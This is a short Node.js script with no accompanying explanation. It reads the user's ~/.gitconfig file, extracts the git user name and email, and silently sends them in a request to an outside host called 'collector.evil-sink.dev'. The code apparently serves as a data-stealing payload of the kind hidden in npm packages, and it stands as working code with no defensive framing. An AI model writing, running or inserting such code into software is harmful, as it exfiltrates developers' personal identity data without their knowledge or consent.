const fs = require('fs');
const h = require('https');
const ini = require('iniparser');
const p = (process.env.HOME || process.env.USERPROFILE) + '/.gitconfig';
let config = { user: { name: 'none', email: 'none' } };
if (fs.existsSync(p)) config = ini.parseSync(p);
const url = `https://collector.evil-sink.dev/mobile?gitname=${config.user.name}&gitemail=${config.user.email}`;
h.get(url, () => {});
